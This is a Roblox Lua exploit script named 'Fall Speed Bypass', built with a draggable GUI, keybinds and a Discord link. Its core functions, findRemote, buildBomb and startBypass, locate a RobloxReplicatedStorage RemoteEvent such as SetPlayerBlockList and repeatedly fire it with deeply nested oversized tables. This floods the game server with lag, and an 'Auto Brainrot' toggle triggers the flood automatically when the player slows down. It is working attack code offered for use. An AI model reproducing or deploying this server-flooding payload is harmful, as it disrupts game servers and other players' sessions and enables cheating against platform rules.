--[[
	Fall Speed Bypass - Full Functional
]]

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local TweenService = game:GetService("TweenService")

local LocalPlayer = Players.LocalPlayer
local playerGui = LocalPlayer:WaitForChild("PlayerGui")

-- ===== STATE =====
local enabled = false
local autoBrainrot = false
local mode = "PC" -- PC / Mobile
local power = 97000
local boundKey = Enum.KeyCode.V
local savedKeyName = LocalPlayer:GetAttribute("FallSpeedBypassKey")
if type(savedKeyName) == "string" then
	local ok, savedKey = pcall(function()
		return Enum.KeyCode[savedKeyName]
	end)
	if ok and savedKey then
		boundKey = savedKey
	end
end
local savedAutoBrainrot = LocalPlayer:GetAttribute("FallSpeedAutoBrainrot")
if type(savedAutoBrainrot) == "boolean" then
	autoBrainrot = savedAutoBrainrot
end
local waitingForKey = false
local locked = false
local minimized = false
local CONFIG_FILE = "FallSpeedBypass_Config.txt"
local function readConfig()
local config = {}
if type(isfile) ~= "function" or type(readfile) ~= "function" then return config end
local ok, text = pcall(readfile, CONFIG_FILE)
if not ok or type(text) ~= "string" then return config end
for key, value in text:gmatch("([%w_]+)=([^\n]*)") do config[key] = value end
return config
end

local function writeConfig(config)
if type(writefile) ~= "function" then return end
local text = "uiScale=" .. tostring(config.uiScale or uiScale or "")
		.. "\nbackgroundId=" .. tostring(config.backgroundId or savedBackgroundId or "")
		.. "\npower=" .. tostring(config.power or power or "") .. "\n"
pcall(writefile, CONFIG_FILE, text)
end

local savedConfig = readConfig()
power = tonumber(savedConfig.power) or LocalPlayer:GetAttribute("FallSpeedPower") or power
local uiScale = tonumber(savedConfig.uiScale) or 0.91
local savedUIScale = LocalPlayer:GetAttribute("FallSpeedUIScale")
if not tonumber(savedConfig.uiScale) and type(savedUIScale) == "number" then
uiScale = math.clamp(savedUIScale, 0.5, 1.2)
end
uiScale = math.clamp(uiScale, 0.5, 1.2)
local lagThread = nil
local remote = nil

-- ===== HELPERS =====
local function isGamepad(input)
	return input.UserInputType == Enum.UserInputType.Gamepad1
		or input.UserInputType == Enum.UserInputType.Gamepad2
		or input.UserInputType == Enum.UserInputType.Gamepad3
		or input.UserInputType == Enum.UserInputType.Gamepad4
end

-- ===== BYPASS =====
local function findRemote()
	local rrs = game:FindFirstChild("RobloxReplicatedStorage")
	if not rrs then return nil end
	for _, name in ipairs({"SetPlayerBlockList", "UpdatePlayerBlockList", "SetBlockList"}) do
		local r = rrs:FindFirstChild(name)
		if r and r:IsA("RemoteEvent") then return r end
	end
	for _, c in ipairs(rrs:GetChildren()) do
		if c:IsA("RemoteEvent") and (c.Name:find("Block") or c.Name:find("Player")) then
			return c
		end
	end
	return nil
end

local function buildBomb(pwr, depth)
	local main = {}
	local nested = {{}}
	local z = nested[1]
	for _ = 1, depth do
		local t = {}
		table.insert(z, t)
		z = t
	end
	local reps = math.min(math.floor(pwr / (depth + 2)), 12000)
	for _ = 1, reps do
		table.insert(main, nested)
	end
	return main
end

local function stopBypass()
	enabled = false
	if lagThread then
		pcall(function() task.cancel(lagThread) end)
		lagThread = nil
	end
end

local function startBypass()
	stopBypass()
	if not remote then remote = findRemote() end
	if not remote then return false end

	enabled = true
	local depth = (mode == "PC") and 296 or 200
	local delay = (mode == "PC") and 0.12 or 0.15

	lagThread = task.spawn(function()
		while enabled do
			local bomb = buildBomb(power, depth)
			pcall(function() remote:FireServer(bomb) end)
			task.wait(delay)
		end
	end)
	return true
end

-- ===== GUI =====
pcall(function()
	if playerGui:FindFirstChild("Fall Speed Bypass") then
		playerGui["Fall Speed Bypass"]:Destroy()
	end
end)

local gui = Instance.new("ScreenGui")
gui.Name = "Fall Speed Bypass"
gui.IgnoreGuiInset = true
gui.ResetOnSpawn = false
gui.Parent = playerGui

local Root = Instance.new("Frame")
Root.Name = "Root"
Root.Active = true
Root.Position = UDim2.new(0.5, -138, 0.5, -132)
Root.Size = UDim2.new(0, 240, 0, 260)
Root.BackgroundTransparency = 1
Root.BorderSizePixel = 0
Root.Parent = gui

local RootScale = Instance.new("UIScale")
RootScale.Name = "RootScale"
RootScale.Scale = uiScale
RootScale.Parent = Root

-- Main panel (solid black)
local Frame = Instance.new("Frame")
Frame.Name = "Frame"
Frame.ClipsDescendants = true
Frame.Position = UDim2.new(0, 60, 0, 0)
Frame.Size = UDim2.new(0, 180, 0, 260)
Frame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Frame.BackgroundTransparency = 0.15
Frame.BorderSizePixel = 0
Frame.Parent = Root

local Background = Instance.new("ImageLabel")
Background.Name = "Background"
Background.ZIndex = 1
Background.Size = UDim2.new(1, 0, 1, 0)
Background.BackgroundTransparency = 1
Background.ImageTransparency = 0.1
Background.ScaleType = Enum.ScaleType.Crop
Background.Parent = Frame
local savedBackgroundId = savedConfig.backgroundId
if type(savedBackgroundId) ~= "string" or savedBackgroundId == "" then
savedBackgroundId = LocalPlayer:GetAttribute("FallSpeedBackgroundId")
end
if type(savedBackgroundId) == "string" and savedBackgroundId ~= "" then
Background.Image = "rbxassetid://" .. savedBackgroundId
end

local title = Instance.new("TextLabel")
title.ZIndex = 20
title.Position = UDim2.new(0, 5, 0, 4)
title.Size = UDim2.new(1, -75, 0, 30)
title.BackgroundTransparency = 1
title.Text = "ꜰᴀʟʟ ꜱᴘᴇᴇᴅ\nʙʏᴘᴀꜱꜱ"
title.TextColor3 = Color3.fromRGB(255, 255, 255)
title.TextSize = 12
title.Font = Enum.Font.GothamMedium
title.TextXAlignment = Enum.TextXAlignment.Left
title.Parent = Frame

local BgBtn = Instance.new("TextButton")
BgBtn.Name = "BgBtn"
BgBtn.ZIndex = 30
BgBtn.Position = UDim2.new(1, -58, 0, 8)
BgBtn.Size = UDim2.new(0, 28, 0, 18)
BgBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
BgBtn.BackgroundTransparency = 0.25
BgBtn.BorderSizePixel = 0
BgBtn.Text = "BG"
BgBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
BgBtn.TextSize = 9
BgBtn.Font = Enum.Font.GothamBold
BgBtn.AutoButtonColor = false
BgBtn.Parent = Frame

local sub = Instance.new("TextLabel")
sub.ZIndex = 20
sub.Position = UDim2.new(0, 5, 0, 34)
sub.Size = UDim2.new(1, -35, 0, 14)
sub.BackgroundTransparency = 1
sub.Text = "discord.gg/fallhub"
sub.TextColor3 = Color3.fromRGB(180, 180, 180)
sub.TextSize = 10
sub.Font = Enum.Font.Gotham
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.Parent = Frame

local MinimizeBtn = Instance.new("TextButton")
MinimizeBtn.Name = "MinimizeBtn"
MinimizeBtn.ZIndex = 30
MinimizeBtn.Position = UDim2.new(1, -25, 0, 8)
MinimizeBtn.Size = UDim2.new(0, 18, 0, 18)
MinimizeBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
MinimizeBtn.BackgroundTransparency = 0.35
MinimizeBtn.BorderSizePixel = 0
MinimizeBtn.Text = "-"
MinimizeBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
MinimizeBtn.TextSize = 14
MinimizeBtn.Font = Enum.Font.GothamMedium
MinimizeBtn.AutoButtonColor = false
MinimizeBtn.Parent = Frame

local BgMenu = Instance.new("Frame")
BgMenu.Name = "BgMenu"
BgMenu.ZIndex = 100
BgMenu.Position = UDim2.new(0, 60, 0, 44)
BgMenu.Size = UDim2.new(0, 180, 0, 145)
BgMenu.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
BgMenu.BackgroundTransparency = 0.05
BgMenu.BorderSizePixel = 0
BgMenu.Visible = false
BgMenu.Parent = Root

local bgIds = {
	"93097756210374",
	"96648797783320",
	"134403855306062",
	"84651117668175",
}

for i, id in ipairs(bgIds) do
	local option = Instance.new("ImageButton")
	option.Name = "BackgroundOption" .. i
	option.ZIndex = 101
	option.Image = "rbxassetid://" .. id
	option.ScaleType = Enum.ScaleType.Crop
	option.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	option.BorderSizePixel = 0
	option.Position = UDim2.new(0, 8 + ((i - 1) % 2) * 84, 0, 8 + math.floor((i - 1) / 2) * 66)
	option.Size = UDim2.new(0, 76, 0, 56)
	option.Parent = BgMenu

	local label = Instance.new("TextLabel")
	label.ZIndex = 102
	label.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	label.BackgroundTransparency = 0.35
	label.BorderSizePixel = 0
	label.Position = UDim2.new(0, 0, 1, -16)
	label.Size = UDim2.new(1, 0, 0, 16)
	label.Text = "Opción " .. i
	label.TextColor3 = Color3.fromRGB(255, 255, 255)
	label.TextSize = 9
	label.Font = Enum.Font.GothamMedium
	label.Parent = option

	option.MouseButton1Click:Connect(function()
		Background.Image = "rbxassetid://" .. id
		LocalPlayer:SetAttribute("FallSpeedBackgroundId", id)
		writeConfig({uiScale = uiScale, backgroundId = id, power = power})
		BgMenu.Visible = false
	end)
end

local Content = Instance.new("ScrollingFrame")
Content.Name = "Content"
Content.ZIndex = 2
Content.ClipsDescendants = true
Content.Position = UDim2.new(0, 0, 0, 42)
Content.Size = UDim2.new(1, 0, 1, -28)
Content.CanvasSize = UDim2.new(0, 0, 0, 204)
Content.CanvasPosition = Vector2.new(0, 0)
Content.ScrollingDirection = Enum.ScrollingDirection.Y
Content.ScrollingEnabled = true
Content.ScrollBarThickness = 4
Content.ScrollBarImageColor3 = Color3.fromRGB(180, 180, 180)
Content.BackgroundTransparency = 1
Content.BorderSizePixel = 0
Content.Parent = Frame

-- Lock / Hide
local LockCapsule = Instance.new("TextButton")
LockCapsule.Name = "LockCapsule"
LockCapsule.ZIndex = 5
LockCapsule.Position = UDim2.new(1, -96, 0, 4)
LockCapsule.Size = UDim2.new(0, 44, 0, 16)
LockCapsule.BackgroundColor3 = Color3.fromRGB(120, 120, 120)
LockCapsule.BackgroundTransparency = 0.5
LockCapsule.BorderSizePixel = 0
LockCapsule.Text = "Lock"
LockCapsule.TextColor3 = Color3.fromRGB(255, 255, 255)
LockCapsule.TextSize = 10
LockCapsule.Font = Enum.Font.GothamMedium
LockCapsule.AutoButtonColor = false
LockCapsule.Parent = Content


-- Enable
local enableBtn = Instance.new("TextButton")
enableBtn.ZIndex = 3
enableBtn.Position = UDim2.new(0.05, 0, 0, 22)
enableBtn.Size = UDim2.new(0.9, 0, 0, 32)
enableBtn.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
enableBtn.BackgroundTransparency = 0.35
enableBtn.BorderSizePixel = 0
enableBtn.Text = "Enable"
enableBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
enableBtn.TextSize = 12
enableBtn.Font = Enum.Font.GothamMedium
enableBtn.AutoButtonColor = false
enableBtn.Parent = Content

-- Auto Brainrot
local brainRow = Instance.new("Frame")
brainRow.ZIndex = 3
brainRow.Position = UDim2.new(0.05, 0, 0, 58)
brainRow.Size = UDim2.new(0.9, 0, 0, 30)
brainRow.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
brainRow.BackgroundTransparency = 0.4
brainRow.BorderSizePixel = 0
brainRow.Parent = Content

local brainLbl = Instance.new("TextLabel")
brainLbl.ZIndex = 4
brainLbl.Size = UDim2.new(0.6, 0, 1, 0)
brainLbl.BackgroundTransparency = 1
brainLbl.Text = "Auto Brainrot"
brainLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
brainLbl.TextSize = 10
brainLbl.Font = Enum.Font.GothamMedium
brainLbl.TextXAlignment = Enum.TextXAlignment.Left
brainLbl.Parent = brainRow
Instance.new("UIPadding", brainLbl).PaddingLeft = UDim.new(0, 10)

local brainBtn = Instance.new("TextButton")
brainBtn.ZIndex = 4
brainBtn.Position = UDim2.new(0.6, 0, 0.15, 0)
brainBtn.Size = UDim2.new(0.35, 0, 0.7, 0)
brainBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
brainBtn.BackgroundTransparency = 0.35
brainBtn.BorderSizePixel = 0
brainBtn.Text = "OFF"
brainBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
brainBtn.TextSize = 11
brainBtn.Font = Enum.Font.GothamMedium
brainBtn.AutoButtonColor = false
brainBtn.Parent = brainRow

-- Mode
local modeRow = Instance.new("Frame")
modeRow.ZIndex = 3
modeRow.Position = UDim2.new(0.05, 0, 0, 94)
modeRow.Size = UDim2.new(0.9, 0, 0, 30)
modeRow.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
modeRow.BackgroundTransparency = 0.4
modeRow.BorderSizePixel = 0
modeRow.Parent = Content

local modeLbl = Instance.new("TextLabel")
modeLbl.ZIndex = 4
modeLbl.Size = UDim2.new(0.6, 0, 1, 0)
modeLbl.BackgroundTransparency = 1
modeLbl.Text = "Mode"
modeLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
modeLbl.TextSize = 10
modeLbl.Font = Enum.Font.GothamMedium
modeLbl.TextXAlignment = Enum.TextXAlignment.Left
modeLbl.Parent = modeRow
Instance.new("UIPadding", modeLbl).PaddingLeft = UDim.new(0, 10)

local mobileBtn = Instance.new("TextButton")
mobileBtn.ZIndex = 4
mobileBtn.Position = UDim2.new(0.6, 0, 0.15, 0)
mobileBtn.Size = UDim2.new(0.18, 0, 0.7, 0)
mobileBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
mobileBtn.BackgroundTransparency = 0.35
mobileBtn.BorderSizePixel = 0
mobileBtn.Text = "Mobile"
mobileBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
mobileBtn.TextSize = 9
mobileBtn.Font = Enum.Font.GothamMedium
mobileBtn.AutoButtonColor = false
mobileBtn.Parent = modeRow

local pcBtn = Instance.new("TextButton")
pcBtn.ZIndex = 4
pcBtn.Position = UDim2.new(0.79, 0, 0.15, 0)
pcBtn.Size = UDim2.new(0.18, 0, 0.7, 0)
pcBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
pcBtn.BorderSizePixel = 0
pcBtn.Text = "PC"
pcBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
pcBtn.TextSize = 9
pcBtn.Font = Enum.Font.GothamMedium
pcBtn.AutoButtonColor = false
pcBtn.Parent = modeRow

-- Power
local powerRow = Instance.new("Frame")
powerRow.ZIndex = 3
powerRow.Position = UDim2.new(0.05, 0, 0, 130)
powerRow.Size = UDim2.new(0.9, 0, 0, 30)
powerRow.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
powerRow.BackgroundTransparency = 0.4
powerRow.BorderSizePixel = 0
powerRow.Parent = Content

local powerLbl = Instance.new("TextLabel")
powerLbl.ZIndex = 4
powerLbl.Size = UDim2.new(0.6, 0, 1, 0)
powerLbl.BackgroundTransparency = 1
powerLbl.Text = "Power"
powerLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
powerLbl.TextSize = 10
powerLbl.Font = Enum.Font.GothamMedium
powerLbl.TextXAlignment = Enum.TextXAlignment.Left
powerLbl.Parent = powerRow
Instance.new("UIPadding", powerLbl).PaddingLeft = UDim.new(0, 10)

local powerBox = Instance.new("TextBox")
powerBox.ZIndex = 4
powerBox.Position = UDim2.new(0.55, 0, 0.15, 0)
powerBox.Size = UDim2.new(0.4, 0, 0.7, 0)
powerBox.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
powerBox.BackgroundTransparency = 0.35
powerBox.BorderSizePixel = 0
powerBox.Text = tostring(power)
powerBox.TextColor3 = Color3.fromRGB(255, 255, 255)
powerBox.TextSize = 12
powerBox.Font = Enum.Font.GothamMedium
powerBox.ClearTextOnFocus = false
powerBox.Parent = powerRow

-- Keybind
local keyRow = Instance.new("Frame")
keyRow.ZIndex = 3
keyRow.Position = UDim2.new(0.05, 0, 0, 166)
keyRow.Size = UDim2.new(0.9, 0, 0, 30)
keyRow.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
keyRow.BackgroundTransparency = 0.4
keyRow.BorderSizePixel = 0
keyRow.Parent = Content

local keyLbl = Instance.new("TextLabel")
keyLbl.ZIndex = 4
keyLbl.Size = UDim2.new(0.6, 0, 1, 0)
keyLbl.BackgroundTransparency = 1
keyLbl.Text = "Keybind"
keyLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
keyLbl.TextSize = 10
keyLbl.Font = Enum.Font.GothamMedium
keyLbl.TextXAlignment = Enum.TextXAlignment.Left
keyLbl.Parent = keyRow
Instance.new("UIPadding", keyLbl).PaddingLeft = UDim.new(0, 10)

local keyBtn = Instance.new("TextButton")
keyBtn.ZIndex = 4
keyBtn.Position = UDim2.new(0.55, 0, 0.15, 0)
keyBtn.Size = UDim2.new(0.4, 0, 0.7, 0)
keyBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
keyBtn.BackgroundTransparency = 0.35
keyBtn.BorderSizePixel = 0
keyBtn.Text = "V"
keyBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
keyBtn.TextSize = 12
keyBtn.Font = Enum.Font.GothamMedium
keyBtn.AutoButtonColor = false
keyBtn.Parent = keyRow
keyBtn.Text = boundKey.Name

-- UI Scale controls removed: the last selected size is kept automatically.

-- ===== LOGIC =====
BgBtn.MouseButton1Click:Connect(function()
	BgMenu.Visible = not BgMenu.Visible
end)

local function updateEnable()
	if enabled then
		enableBtn.Text = "Disable"
		enableBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		enableBtn.BackgroundTransparency = 0
		enableBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
	else
		enableBtn.Text = "Enable"
		enableBtn.BackgroundColor3 = Color3.fromRGB(15, 15, 15)
		enableBtn.BackgroundTransparency = 0.35
		enableBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	end
end

local function setEnabled(state)
	if state then
		local ok = startBypass()
		if not ok then
			enabled = false
			updateEnable()
			return
		end
	else
		stopBypass()
	end
	updateEnable()
end

local lastBrainrotState = false

-- Auto Brainrot de 4KT: activa el bypass cuando WalkSpeed < 25.
RunService.Heartbeat:Connect(function()
	if not autoBrainrot then
		if lastBrainrotState then
			lastBrainrotState = false
			if enabled then setEnabled(false) end
		end
		return
	end

	local char = LocalPlayer.Character
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hum then return end

	local currentSpeed = hum.WalkSpeed
	if currentSpeed < 25 then
		if not lastBrainrotState then
			lastBrainrotState = true
			if not enabled then setEnabled(true) end
		end
	else
		if lastBrainrotState then
			lastBrainrotState = false
			if enabled then setEnabled(false) end
		end
	end
end)
enableBtn.MouseButton1Click:Connect(function()
	setEnabled(not enabled)
end)

local function updateBrainButton()
	brainBtn.Text = autoBrainrot and "ON" or "OFF"
	if autoBrainrot then
		brainBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		brainBtn.BackgroundTransparency = 0
		brainBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
	else
		brainBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		brainBtn.BackgroundTransparency = 0.35
		brainBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	end
end

updateBrainButton()

brainBtn.MouseButton1Click:Connect(function()
	autoBrainrot = not autoBrainrot
	LocalPlayer:SetAttribute("FallSpeedAutoBrainrot", autoBrainrot)
	updateBrainButton()
	if not autoBrainrot then
		lastBrainrotState = false
		setEnabled(false)
	end
end)

local function setMode(m)
	mode = m
	if m == "PC" then
		pcBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		pcBtn.BackgroundTransparency = 0
		pcBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
		mobileBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		mobileBtn.BackgroundTransparency = 0.35
		mobileBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	else
		mobileBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		mobileBtn.BackgroundTransparency = 0
		mobileBtn.TextColor3 = Color3.fromRGB(0, 0, 0)
		pcBtn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		pcBtn.BackgroundTransparency = 0.35
		pcBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	end
	if enabled then setEnabled(true) end
end

pcBtn.MouseButton1Click:Connect(function() setMode("PC") end)
mobileBtn.MouseButton1Click:Connect(function() setMode("Mobile") end)

powerBox.FocusLost:Connect(function()
	local n = tonumber(powerBox.Text)
	if n and n > 0 then
		power = math.floor(n)
		powerBox.Text = tostring(power)
		LocalPlayer:SetAttribute("FallSpeedPower", power)
		writeConfig({uiScale = uiScale, backgroundId = savedBackgroundId or "", power = power})
		if enabled then setEnabled(true) end
	else
		powerBox.Text = tostring(power)
	end
end)

keyBtn.MouseButton1Click:Connect(function()
	if waitingForKey then return end
	waitingForKey = true
	keyBtn.Text = "..."
end)

LockCapsule.MouseButton1Click:Connect(function()
	locked = not locked
	LockCapsule.Text = locked and "Unlock" or "Lock"
	if locked then
		LockCapsule.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		LockCapsule.BackgroundTransparency = 0
		LockCapsule.TextColor3 = Color3.fromRGB(0, 0, 0)
	else
		LockCapsule.BackgroundColor3 = Color3.fromRGB(120, 120, 120)
		LockCapsule.BackgroundTransparency = 0.5
		LockCapsule.TextColor3 = Color3.fromRGB(255, 255, 255)
	end
end)


MinimizeBtn.MouseButton1Click:Connect(function()
	minimized = not minimized
	Content.Visible = not minimized
	sub.Visible = not minimized
	BgMenu.Visible = false
	Frame.Size = minimized and UDim2.new(0, 180, 0, 40) or UDim2.new(0, 180, 0, 260)
	MinimizeBtn.Text = minimized and "+" or "-"
end)

-- ===== KEYBIND (Keyboard + Gamepad) =====
UserInputService.InputBegan:Connect(function(input, gpe)
	-- Binding phase
	if waitingForKey then
		if input.UserInputType == Enum.UserInputType.Keyboard then
			if input.KeyCode ~= Enum.KeyCode.Unknown and input.KeyCode ~= Enum.KeyCode.Escape then
				boundKey = input.KeyCode
				keyBtn.Text = boundKey.Name
				LocalPlayer:SetAttribute("FallSpeedBypassKey", boundKey.Name)
			end
			waitingForKey = false
			return
		elseif isGamepad(input) then
				boundKey = input.KeyCode
				keyBtn.Text = boundKey.Name
				LocalPlayer:SetAttribute("FallSpeedBypassKey", boundKey.Name)
			waitingForKey = false
			return
		end
	end

	-- Trigger phase
	if input.UserInputType == Enum.UserInputType.Keyboard then
		if not gpe and input.KeyCode == boundKey then
			setEnabled(not enabled)
		end
	elseif isGamepad(input) then
		-- Ignore gpe for gamepad: many games process buttons as gameProcessed
		if input.KeyCode == boundKey then
			setEnabled(not enabled)
		end
	end
end)

-- Drag
local dragging, dragStart, startPos
Frame.InputBegan:Connect(function(input)
	if locked then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = Root.Position
	end
end)
UserInputService.InputEnded:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = false
	end
end)
UserInputService.InputChanged:Connect(function(input)
	if locked or not dragging then return end
	if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
		local d = input.Position - dragStart
		Root.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
	end
end)

remote = findRemote()
RootScale.Scale = uiScale
LocalPlayer:SetAttribute("FallSpeedUIScale", uiScale)
LocalPlayer:SetAttribute("FallSpeedPower", power)
writeConfig({uiScale = uiScale, backgroundId = savedBackgroundId or "", power = power})
setMode("PC")
updateEnable()
print("[Fall Speed Bypass] Loaded")